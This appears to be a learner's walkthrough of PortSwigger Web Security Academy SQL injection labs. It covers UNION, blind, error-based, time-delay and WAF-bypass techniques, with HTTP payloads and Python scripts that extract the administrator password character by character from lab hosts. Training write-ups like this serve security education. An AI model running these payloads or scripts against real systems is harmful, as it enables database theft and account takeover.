# SQL Injection - PortSwigger Web Security Academy

![SQL Injection](images/overview/sql-injection.png)

﷽

## Concept

SQL injection is a vulnerability that allows an attacker to interfere with the queries an application makes to its database. It typically occurs when user-supplied data is included in a SQL query without proper sanitization or parameterization, letting an attacker alter the query's structure and execute unintended commands. Consequences include bypassing authentication, retrieving hidden data, extracting data from other tables, modifying or deleting data, and in some cases executing commands on the underlying server.

Prevention involves using parameterized queries (prepared statements), never concatenating user input into SQL strings, and applying least-privilege database accounts.

---

<details>
<summary>1. Retrieving hidden data</summary>

**Screenshots:**

![Error single quote](images/01-retrieving-hidden-data/01-error-single-quote.png)
![Comment out rest](images/01-retrieving-hidden-data/02-comment-out-rest.png)
![OR 1=0 false condition](images/01-retrieving-hidden-data/03-or-1-0-false-condition.png)
![OR 1=1 all products](images/01-retrieving-hidden-data/04-or-1-1-all-products.png)
![Access](images/01-retrieving-hidden-data/access.png)
![Parameter Lifestyles](images/01-retrieving-hidden-data/parameter-Lifestyles.png)

The lab contains a SQL injection vulnerability in the product category filter. The query is:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Baseline request:

```http
GET /filter?category=Lifestyle HTTP/2
```

Injecting a single quote causes a database error:

```http
GET /filter?category=Lifestyle' HTTP/2
```

Commenting out the rest of the query with `--`:

```http
GET /filter?category=Lifestyle'-- HTTP/2
```

Using `OR 1=1` to make the condition always true and display all products including unreleased ones:

```http
GET /filter?category=Lifestyle' OR 1=1-- HTTP/2
```

</details>

---

<details>
<summary>2. Login bypass</summary>

**Screenshots:**

![Access](images/02-login-bypass/access.png)
![Error](images/02-login-bypass/error.png)
![Forward](images/02-login-bypass/forward.png)
![Go my account and login](images/02-login-bypass/go-my-account-and-login.png)
![My account get login administrator](images/02-login-bypass/my-account-get-login-administrator.png)
![Repeater](images/02-login-bypass/repeater.png)

The lab contains a SQL injection vulnerability in the login function.

Using Burp Suite, intercept the login request and modify the username parameter to:

```
administrator'--
```

The resulting SQL query becomes:

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = '...'
```

The password check is commented out, allowing login as administrator without knowing the password.

</details>

---

<details>
<summary>4. Database version on MySQL and Microsoft</summary>

**Screenshots:**

![Cheatsheet](images/04-db-version-mysql-microsoft/cheatsheet.png)
![Check version](images/04-db-version-mysql-microsoft/check-version.png)
![Error comment](images/04-db-version-mysql-microsoft/error-comment.png)
![Error order by 3](images/04-db-version-mysql-microsoft/error-order-by-3.png)
![Error](images/04-db-version-mysql-microsoft/error.png)
![Gift parameter](images/04-db-version-mysql-microsoft/gift-parameter.png)
![Give UNION SELECT NULL NULL](images/04-db-version-mysql-microsoft/give-union-select-null-null.png)
![HTTP history to repeater](images/04-db-version-mysql-microsoft/http-history-to-repeater.png)
![Input string vuln](images/04-db-version-mysql-microsoft/input-string-vuln.png)
![Open](images/04-db-version-mysql-microsoft/open.png)
![Order by 1](images/04-db-version-mysql-microsoft/order-by-1.png)
![Order by 2](images/04-db-version-mysql-microsoft/order-by-2.png)
![Success comment](images/04-db-version-mysql-microsoft/success-comment.png)

The lab contains a SQL injection vulnerability in the product category filter. The goal is to display the database version string.

Single quote causes a `500 Internal Server Error`:

```http
GET /filter?category=Gifts' HTTP/2
```

Commenting out the rest returns `200 OK`:

```http
GET /filter?category=Gifts'-- HTTP/2
```

Determining column count with `ORDER BY`:

```http
GET /filter?category=Gifts'+ORDER+BY+1-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+2-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+3-- HTTP/2   -- 500 Internal Server Error
```

The query returns 2 columns. UNION attack:

```http
GET /filter?category=Gifts'+UNION+SELECT+NULL,NULL-- HTTP/2
```

Retrieving the database version:

```http
GET /filter?category=Gifts'+UNION+SELECT+@@version,NULL-- HTTP/2
```

The version string retrieved is: `8.0.42-0ubuntu0.20.04.1` (MySQL).

</details>

---

<details>
<summary>5. Listing database contents on non-Oracle databases</summary>

**Screenshots:**

![Error order by 3](images/05-db-contents-non-oracle/error-order-by-3.png)
![Find users tables](images/05-db-contents-non-oracle/find-users-tables.png)
![Open](images/05-db-contents-non-oracle/open.png)
![Params gift active proxy](images/05-db-contents-non-oracle/params-gift-active-proxy.png)
![Send repeater](images/05-db-contents-non-oracle/send-repeater.png)
![Success get credential administrator](images/05-db-contents-non-oracle/success-get-credential-administrator.png)
![Success get credential columns](images/05-db-contents-non-oracle/success-get-credential-columns.png)
![Success login credentials](images/05-db-contents-non-oracle/success-login-credentials.png)
![Test comment](images/05-db-contents-non-oracle/test-comment.png)
![Test error](images/05-db-contents-non-oracle/test-error.png)
![Test listing tables](images/05-db-contents-non-oracle/test-listing-tables.png)
![Test order by 1](images/05-db-contents-non-oracle/test-order-by-1.png)
![Test order by 2](images/05-db-contents-non-oracle/test-order-by-2.png)
![Test union null](images/05-db-contents-non-oracle/test-union-null.png)
![Test union string](images/05-db-contents-non-oracle/test-union-string.png)
![Verify credentials](images/05-db-contents-non-oracle/verify-credentials.png)

The lab contains a SQL injection vulnerability in the product category filter. The goal is to list database contents and obtain the administrator username and password.

Single quote causes a `500 Internal Server Error`:

```http
GET /filter?category=Gifts' HTTP/2
```

Commenting out returns `200 OK`:

```http
GET /filter?category=Gifts'-- HTTP/2
```

Column count:

```http
GET /filter?category=Gifts'+ORDER+BY+1-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+2-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+3-- HTTP/2   -- 500 Internal Server Error
```

2 columns. UNION attack:

```http
GET /filter?category=Gifts'+UNION+SELECT+NULL,NULL-- HTTP/2
```

Checking string column:

```http
GET /filter?category=Gifts'+UNION+SELECT+'A','B'-- HTTP/2
```

Listing tables:

```http
GET /filter?category=Gifts'+UNION+SELECT+table_name,NULL+FROMinformation_schema.tables-- HTTP/2
```

Tables found include `users`, `pg_attribute`, `pg_rules`, etc.

Listing columns of the users table:

```http
GET /filter?category=Gifts'+UNION+SELECT+column_name,NULL+FROMinformation_schema.columns+WHERE+table_name='users'-- HTTP/2
```

Columns found: `email`, `username_ulybzn`, `password` (inferred).

Extracting credentials:

```http
GET /filter?category=Gifts'+UNION+SELECT+username,password+FROM+users-- HTTP/2
```

Results: `wiener` / `4finpxteagdnnwxcu6bs`, and `administrator` / (retrieved password).

Log in as administrator with the extracted credentials.

</details>

---

<details>
<summary>7. UNION attack determining number of columns</summary>

**Screenshots:**

![Access](images/07-union-column-count/access.png)
![Add + representation](images/07-union-column-count/add-+-repersentation.png)
![Change NULL](images/07-union-column-count/change-NULL.png)
![Comments](images/07-union-column-count/comments.png)
![Error in ORDER BY 4](images/07-union-column-count/Error-in-ORDER-BY-4.png)
![Error](images/07-union-column-count/error.png)
![Go to search parameter Pets](images/07-union-column-count/go-to-search-parameter-Pets.png)
![Intercept](images/07-union-column-count/intercept.png)
![ORDER BY 1](images/07-union-column-count/ORDER-BY-1.png)
![ORDER BY 2](images/07-union-column-count/ORDER-BY-2.png)
![ORDER BY 3](images/07-union-column-count/ORDER-BY-3.png)
![ORDER BY give detected select table in 3](images/07-union-column-count/ORDER-BY-give-a-detected-select-table-in-3.png)
![Success](images/07-union-column-count/success.png)

The lab contains a SQL injection vulnerability in the product category filter. The first step of a UNION attack is determining the number of columns.

Single quote causes a `500 Internal Server Error`:

```http
GET /filter?category=' HTTP/2
```

ORDER BY to determine column count:

```http
GET /filter?category='ORDER+BY+1-- HTTP/2   -- 200 OK
GET /filter?category='ORDER+BY+2-- HTTP/2   -- 200 OK
GET /filter?category='ORDER+BY+3-- HTTP/2   -- 200 OK
GET /filter?category='ORDER+BY+4-- HTTP/2   -- 500 Internal Server Error
```

3 columns. UNION SELECT test:

```http
GET /filter?category='UNION+SELECT+1,2,3-- HTTP/2   -- 500 Internal Server Error
GET /filter?category='UNION+SELECT+NULL,NULL,NULL-- HTTP/2   -- 200 OK
```

The query returns 3 columns, all nullable.

</details>

---

<details>
<summary>8. UNION attack finding a column containing text</summary>

**Screenshots:**

![Access](images/08-union-text-column/access.png)
![Change NULL](images/08-union-text-column/change-NULL.png)
![Comments](images/08-union-text-column/comments.png)
![Error in ORDER BY 4](images/08-union-text-column/Error-in-ORDER-BY-4.png)
![Error](images/08-union-text-column/error.png)
![Intercept and repeater](images/08-union-text-column/intercept-and-repeater.png)
![Open Gifts parameter](images/08-union-text-column/Open-Gifts-parameter.png)
![ORDER BY 1](images/08-union-text-column/ORDER-BY-1.png)
![ORDER BY 2](images/08-union-text-column/ORDER-BY-2.png)
![ORDER BY 3](images/08-union-text-column/ORDER-BY-3.png)
![Response success](images/08-union-text-column/response-success.png)

The lab contains a SQL injection vulnerability in the product category filter. The goal is to find a column containing text (string type).

ORDER BY determines 3 columns:

```http
GET /filter?category=Gifts'+ORDER+BY+1-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+2-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+3-- HTTP/2   -- 200 OK
GET /filter?category=Gifts'+ORDER+BY+4-- HTTP/2   -- 500 Internal Server Error
```

UNION SELECT with all NULL:

```http
GET /filter?category=Gifts'+UNION+SELECT+NULL,NULL,NULL-- HTTP/2   -- 200 OK
```

Testing each column with a string:

```http
GET /filter?category=Gifts'+UNION+SELECT+'A',NULL,NULL-- HTTP/2
GET /filter?category=Gifts'+UNION+SELECT+NULL,'A',NULL-- HTTP/2
GET /filter?category=Gifts'+UNION+SELECT+NULL,NULL,'A'-- HTTP/2
```

The column that accepts a string without error is identified. The lab goal is to make the database retrieve the string `uoAwik`.

</details>

---

<details>
<summary>9. UNION attack retrieving data from other tables</summary>

**Screenshots:**

![Access](images/09-union-retrieve-data/access.png)
![Change NULL](images/09-union-retrieve-data/change-NULL.png)
![Change tables input string](images/09-union-retrieve-data/change-tables-input-string.png)
![Comments](images/09-union-retrieve-data/comments.png)
![Copy paste URL](images/09-union-retrieve-data/copy-paste-url.png)
![Error in ORDER BY 3](images/09-union-retrieve-data/error-in-ORDER-BY-3.png)
![Error](images/09-union-retrieve-data/error.png)
![Intercept and repeater](images/09-union-retrieve-data/intercept-and-repeater.png)
![Leak](images/09-union-retrieve-data/leak.png)
![Login](images/09-union-retrieve-data/login.png)
![Open Gifts parameter](images/09-union-retrieve-data/Open-Gifts-parameter.png)
![Open response](images/09-union-retrieve-data/open-respone.png)
![ORDER BY 1](images/09-union-retrieve-data/ORDER-BY-1.png)
![ORDER BY 2](images/09-union-retrieve-data/ORDER-BY-2.png)
![Statments username password](images/09-union-retrieve-data/statments-username-password.png)
![Success login](images/09-union-retrieve-data/success-login.png)

The lab contains a SQL injection vulnerability in the product category filter. The goal is to retrieve data from the `users` table and log in as administrator.

Column count is 3. UNION SELECT retrieving usernames and passwords:

```http
GET /filter?category=Gifts'+UNION+SELECT+username,password+from+users-- HTTP/2
```

Results leaked: `wiener` / `4finpxteagdnnwxcu6bs`, and `administrator` / (password).

Log in as administrator with the extracted credentials.

</details>

---

<details>
<summary>10. UNION attack retrieving multiple values in a single column</summary>

**Screenshots:**

![Access](images/10-union-multiple-values/access.png)
![Comments](images/10-union-multiple-values/comments.png)
![Error change tables input string](images/10-union-multiple-values/error-change-tables-input-string.png)
![Error in ORDER BY 3](images/10-union-multiple-values/error-in-ORDER-BY-3.png)
![Error input | string concatenation](images/10-union-multiple-values/error-input-|-string-concatenation.png)
![Error input ||| string concatenation](images/10-union-multiple-values/error-input-|||-string-concatenation.png)
![Error input |||| string concatenation](images/10-union-multiple-values/error-input-||||-string-concatenation.png)
![Error](images/10-union-multiple-values/error.png)
![Intercept and repeater](images/10-union-multiple-values/intercept-and-repeater.png)
![Login](images/10-union-multiple-values/login.png)
![Open Pets parameter](images/10-union-multiple-values/Open-Pets-parameter.png)
![Opsgrep string concatenation references](images/10-union-multiple-values/opsgrep-string-concatenation-references.png)
![ORDER BY 1](images/10-union-multiple-values/ORDER-BY-1.png)
![ORDER BY 2](images/10-union-multiple-values/ORDER-BY-2.png)
![PortSwigger string concatenation reference](images/10-union-multiple-values/portswigger-string-concatenation-reference.png)
![Success change tables input null](images/10-union-multiple-values/success-change-tables-input-null.png)
![Success change tables input string b](images/10-union-multiple-values/success-change-tables-input-string-b.png)
![Success login](images/10-union-multiple-values/success-login.png)
![Success spawn users password input ||''|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||''||-string-concatenation.png)
![Success spawn users password input ||'+'|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||'+'||-string-concatenation.png)
![Success spawn users password input ||'_'|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||'_'||-string-concatenation.png)
![Success spawn users password input ||'~'|| string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||'~'||-string-concatenation.png)
![Success spawn users password input || string concatenation](images/10-union-multiple-values/success-spawn-users-password-input-||-string-concatenation.png)
![Union select statments error](images/10-union-multiple-values/union-select-statments-error.png)

The lab contains a SQL injection vulnerability in the product category filter. The goal is to retrieve multiple values (username and password) in a single column using string concatenation.

Column count is 2 (second column accepts strings). UNION attack:

```http
GET /filter?category=Pets'+UNION+SELECT+NULL,username||password+FROM+users-- HTTP/2
```

Various concatenation operators tested:

- `username||''||password`
- `username||'+'||password`
- `username||'_'||password`
- `username||'~'||password`
- `username||password`

String concatenation reference (SQL Server): `CONCAT(argument1, argument2 [, argumentN ])` and `CONCAT_WS(', ', ...)`.

The concatenated username and password are retrieved in a single column, then used to log in as administrator.

</details>

---

<details>
<summary>11. Blind SQL injection with conditional responses</summary>

**Screenshots:**

![Go my login](images/11-blind-conditional-responses/go-my-login.png)
![Login administrator](images/11-blind-conditional-responses/login-administrator.png)
![Open](images/11-blind-conditional-responses/open.png)
![Python script](images/11-blind-conditional-responses/python-script.png)
![Run python script](images/11-blind-conditional-responses/run-python-script.png)
![Send repeater](images/11-blind-conditional-responses/send-repeater.png)
![Test comment](images/11-blind-conditional-responses/test-comment.png)
![Test length gt 15](images/11-blind-conditional-responses/test-length-gt-15.png)
![Test length gt 19](images/11-blind-conditional-responses/test-length-gt-19.png)
![Test length gt 1](images/11-blind-conditional-responses/test-length-gt-1.png)
![Test length gt 20](images/11-blind-conditional-responses/test-length-gt-20.png)
![Test request normal](images/11-blind-conditional-responses/test-request-normal.png)
![Test single quote welcome back](images/11-blind-conditional-responses/test-single-quote-welcome-back.png)
![Test substring progress](images/11-blind-conditional-responses/test-substring-progress.png)
![Verify users table](images/11-blind-conditional-responses/verify-users-table.png)

The lab contains a blind SQL injection vulnerability. The application uses a `TrackingId` cookie in a SQL query. Results are not returned, but a `Welcome back` message appears when the condition is true.

Normal request:

```http
GET /login HTTP/2
Cookie: TrackingId=71tmSDEgpF70MxuS; session=...
```

Single quote breaks the query:

```http
GET /login HTTP/2
Cookie: TrackingId=71tmSDEgpF70MxuS'; session=...
```

`Welcome back` message appears, confirming injection.

Verifying the `users` table exists:

```http
Cookie: TrackingId=71tmSDEgpF70MxuS' AND (SELECT 'a' FROM users LIMIT 1) = 'a'--+ session=...
```

Password length enumeration:

```http
Cookie: TrackingId=71tmSDEgpF70MxuS' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password) > 1) = 'a'--+ session=...
Cookie: TrackingId=71tmSDEgpF70MxuS' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password) > 15) = 'a'--+ session=...
Cookie: TrackingId=71tmSDEgpF70MxuS' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password) > 19) = 'a'--+ session=...
Cookie: TrackingId=71tmSDEgpF70MxuS' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password) > 20) = 'a'--+ session=...
```

Password character enumeration with `SUBSTRING`:

```http
Cookie: TrackingId=71tmSDEgpF70MxuS' AND (SELECT SUBSTRING(password,1,1)='a' FROM users WHERE username='administrator')='a'--+ session=...
```

A Python script automates the extraction:

```python
import requests
import string

url = "https://0a10003803f349cf80be26a5007c00d1.web-security-academy.net/login"

tracking_id = "7Itm5DEgpF70MXu9"
session = "3mQEAdAHV0kDtdwEARtu43bCdwniet64"

chars = string.ascii_lowercase + string.digits
password = ""

for position in range(1, 31):
    for char in chars:
        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT SUBSTRING(password,{position},1) FROM users WHERE username='administrator')='{char}'--",
            "session": session
        }

        response = requests.get(url, cookies=cookies)

        if "Welcome back!" in response.text:
            password += char
            print(f"[+] {position}: {char} -> {password}")
            break

print(f"\nPassword: {password}")
```

The administrator password is extracted character by character, then used to log in.

</details>

---

<details>
<summary>12. Blind SQL injection with conditional errors</summary>

**Screenshots:**

![01 access](images/12-blind-conditional-errors/01-access.png)
![02 open pages](images/12-blind-conditional-errors/02-open-pages.png)
![03 activate proxy](images/12-blind-conditional-errors/03-activate-proxy.png)
![04 send request to repeater](images/12-blind-conditional-errors/04-send-request-to-repeater.png)
![05 test single quote](images/12-blind-conditional-errors/05-test-single-quote.png)
![06 test sql comment](images/12-blind-conditional-errors/06-test-sql-comment.png)
![07 test true condition](images/12-blind-conditional-errors/07-test-true-condition.png)
![08 test false condition](images/12-blind-conditional-errors/08-test-false-condition.png)
![09 password length greater than 1](images/12-blind-conditional-errors/09-password-length-greater-than-1.png)
![10 password length greater than 100](images/12-blind-conditional-errors/10-password-length-greater-than-100.png)
![11 password length result](images/12-blind-conditional-errors/11-password-length-result.png)
![12 password length enumeration script](images/12-blind-conditional-errors/12-password-length-enumeration-script.png)
![13 test substring password](images/12-blind-conditional-errors/13-test-substring-password.png)
![14 password character enumeration script](images/12-blind-conditional-errors/14-password-character-enumeration-script.png)
![15 administrator password extracted](images/12-blind-conditional-errors/15-administrator-password-extracted.png)
![16 administrator login](images/12-blind-conditional-errors/16-administrator-login.png)
![17 login success](images/12-blind-conditional-errors/17-login-success.png)

The lab contains a blind SQL injection vulnerability in the `TrackingId` cookie. The application returns different responses (or errors) based on whether a condition is true or false.

Single quote:

```http
GET / HTTP/2
Cookie: TrackingId=cfOTIMBUESOXtwjS'; session=...
```

SQL comment:

```http
Cookie: TrackingId=cfOTIMBUESOXtwjS'-- session=...
```

True condition using `CASE`:

```http
Cookie: TrackingId=...' AND CASE WHEN (SELECT ... FROM dual)='a' THEN 1 ELSE CAST('a' AS INT) END-- session=...
```

Password length enumeration script:

```python
import requests

url = "https://0aef008f04667a9c83ee831e004800e8.web-security-academy.net/"

tracking_id = "cf0TIM6uE9oXtwj5"
session = "CN3T8AJ1GDQhTbXSNaVdhu020gESmoic"

# Detect password length
for length in range(1, 31):

    # Inject conditional error into TrackingId
    cookies = {
        "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN LENGTH(password) > {length} THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--",
        "session": session
    }

    # Send request and check HTTP response
    response = requests.get(url, cookies=cookies)

    # HTTP 500 indicates condition TRUE
    if response.status_code == 500:
        print(f"[+] Length > {length}: TRUE")

    # HTTP 200 indicates condition FALSE
    else:
        print(f"[+] Password length: {length}")
        break
```

Password character enumeration script:

```python
import requests
import string

url = "https://0aef008f04667a9c83ee831e004800e8.web-security-academy.net/"

tracking_id = "cf0TIM6uE9oXtwj5"
session = "CN3T8AJ1GDQhTbXSNaVdhu020gESmoic"

chars = string.ascii_letters + string.digits
password = ""

for position in range(1, 21):
    for char in chars:

        cookies = {
            "TrackingId": f"{tracking_id}' AND (SELECT CASE WHEN SUBSTR(password,{position},1)='{char}' THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a'--",
            "session": session
        }

        response = requests.get(url, cookies=cookies)

        if response.status_code == 500:
            password += char
            print(f"[+] {position}: {char} -> {password}")
            break

print(f"\nPassword: {password}")
```

Password extraction progress: `1: 8 -> 8`, `2: 1 -> B1`, `3: 2 -> B12`, etc.

Log in as administrator with the extracted password.

</details>

---

<details>
<summary>13. Visible error-based SQL injection</summary>

**Screenshots:**

![01 access](images/13-visible-error-based/01-access.png)
![02 send to repeater](images/13-visible-error-based/02-send-to-repeater.png)
![03 single quote](images/13-visible-error-based/03-single-quote.png)
![04 sql comments](images/13-visible-error-based/04-sql-comments.png)
![05 cast integer false](images/13-visible-error-based/05-cast-integer-false.png)
![06 cast integer true](images/13-visible-error-based/06-cast-integer-true.png)
![07 extract username](images/13-visible-error-based/07-extract-username.png)
![08 limit one username](images/13-visible-error-based/08-limit-one-username.png)
![09 extract password](images/13-visible-error-based/09-extract-password.png)
![10 clear cookie retry](images/13-visible-error-based/10-clear-cookie-retry.png)
![11 administrator login](images/13-visible-error-based/11-administrator-login.png)
![12 completed](images/13-visible-error-based/12-completed.png)

The lab contains a visible error-based SQL injection vulnerability in the `TrackingId` cookie. Errors are displayed directly in the response.

Single quote causes an error:

```http
GET / HTTP/2
Cookie: TrackingId=...'; session=...
```

Using `CAST` to extract data via error messages:

```http
Cookie: TrackingId=...' AND CAST((SELECT username FROM users LIMIT 1) AS int)=0-- session=...
```

The error message reveals the username. Similarly for password:

```http
Cookie: TrackingId=...' AND CAST((SELECT password FROM users LIMIT 1) AS int)=0-- session=...
```

Log in as administrator with the extracted credentials.

</details>

---

<details>
<summary>14/15. Blind SQL injection with time delays and information retrieval</summary>

**Screenshots:**

![Access](images/14-blind-time-delays/access.png)
![Administrator login page](images/14-blind-time-delays/administrator-login-page.png)
![Capture request repeater](images/14-blind-time-delays/capture-request-repeater.png)
![Confirm password length 20](images/14-blind-time-delays/confirm-password-length-20.png)
![Extract password python](images/14-blind-time-delays/extract-password-python.png)
![Identify users table](images/14-blind-time-delays/identify-users-table.png)
![Test false condition](images/14-blind-time-delays/test-false-condition.png)
![Test password character](images/14-blind-time-delays/test-password-character.png)
![Test password length 10](images/14-blind-time-delays/test-password-length-10.png)
![Test password length 1](images/14-blind-time-delays/test-password-length-1.png)
![Test pg sleep time delay](images/14-blind-time-delays/test-pg-sleep-time-delay.png)
![Test true condition](images/14-blind-time-delays/test-true-condition.png)
![Verify administrator username](images/14-blind-time-delays/verify-administrator-username.png)
![Verify zeroday username](images/14-blind-time-delays/verify-zeroday-username.png)

The lab contains a blind SQL injection vulnerability with time delays in the `TrackingId` cookie. The `pg_sleep` function causes a measurable delay when a condition is true.

Time delay reference:

- Oracle: `dbms_pipe.receive_message(('a'),10)`
- Microsoft: `WAITFOR DELAY '0:0:10'`

Test payload:

```http
Cookie: TrackingId=UUHanp4idxPsHxuz' || (SELECT CASE WHEN (...) THEN pg_sleep(10) ELSE 0 END) -- session=...
```

Verifying the `users` table and `administrator` username:

```http
Cookie: TrackingId=...' || (SELECT CASE WHEN (SELECT username FROM users LIMIT 1)='administrator' THEN pg_sleep(10) ELSE 0 END) -- session=...
```

Password length confirmed as 20 characters.

Password character enumeration script:

```python
import requests
import string
import time

url = "https://0a7800c3041616da80c6216900aa0033.web-security-academy.net/"
tracking_id = "UUHgnp4idxP5HXuZ"
session = "lxguDCkoOTdbg9IixxExVJvwgCUFEWhH"

delay, threshold, max_length = 10, 9.5, 50
chars = string.ascii_lowercase + string.digits

http = requests.Session()
http.headers["User-Agent"] = "Mozilla/5.0"

password = ""

print("[*] Time-Based Blind SQLi")
print("[*] Extracting administrator password...\n")

for pos in range(1, max_length + 1):
    for char in chars:

        cookies = {
            "TrackingId": (
                f"{tracking_id}'||(SELECT CASE WHEN "
                f"SUBSTRING(password,{pos},1)='{char}' "
                f"THEN pg_sleep({delay}) ELSE pg_sleep(0) END "
                "FROM users WHERE username='administrator')--"
            ),
            "session": session
        }

        try:
            start = time.perf_counter()
            http.get(url, cookies=cookies, timeout=delay + 10)
            elapsed = time.perf_counter() - start

            if elapsed >= threshold:
                password += char
                print(f"[+] {pos:02}: {char} | {elapsed * 1000:.2f} ms")
                break

        except requests.RequestException:
            continue
    else:
        print(f"\n[!] Extraction stopped at position {pos}.")
        break

print(f"\n[+] Password: {password}")
```

Log in as administrator with the extracted password.

</details>

---

<details>
<summary>18. SQL injection with filter bypass via XML encoding</summary>

**Screenshots:**

![Administrator login](images/18-xml-filter-bypass/administrator-login.png)
![Capture XML request repeater](images/18-xml-filter-bypass/capture-xml-request-repeater.png)
![Extract usernames passwords](images/18-xml-filter-bypass/extract-usernames-passwords.png)
![Hex entities encoding](images/18-xml-filter-bypass/hex-entities-encoding.png)
![Information schema table enumeration](images/18-xml-filter-bypass/information-schema-table-enumeration.png)
![Open](images/18-xml-filter-bypass/open.png)
![Order by 1 column test](images/18-xml-filter-bypass/order-by-1-column-test.png)
![Order by 2 column error](images/18-xml-filter-bypass/order-by-2-column-error.png)
![SQL injection WAF blocked](images/18-xml-filter-bypass/sql-injection-waf-blocked.png)
![Time based sqli test](images/18-xml-filter-bypass/time-based-sqli-test.png)
![Union select null test](images/18-xml-filter-bypass/union-select-null-test.png)
![Users table column enumeration](images/18-xml-filter-bypass/users-table-column-enumeration.png)
![Users table discovery](images/18-xml-filter-bypass/users-table-discovery.png)

The lab contains a SQL injection vulnerability in the stock check feature. Input is filtered/WAF-blocked, so XML encoding (hex entities) is used to bypass the filter.

Request to `/product/stock` with XML-encoded payload:

```http
POST /product/stock HTTP/2
Host: 0a580047036b144683768ec800bc007b.web-security-academy.net
Cookie: session=t8VcpyAar037ieSyUj sbhypbari ybadMa
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
```

The payload uses XML hex entities to encode SQL keywords that would otherwise be blocked by the WAF.

Column count determination:

```xml
-- ORDER BY 1 returns 200 OK
-- ORDER BY 2 returns error
```

1 column. UNION SELECT:

```xml
-- UNION SELECT NULL returns 200 OK
```

Table enumeration via `information_schema.tables`, column enumeration of the `users` table, then extracting usernames and passwords.

Log in as administrator with the extracted credentials.

</details>
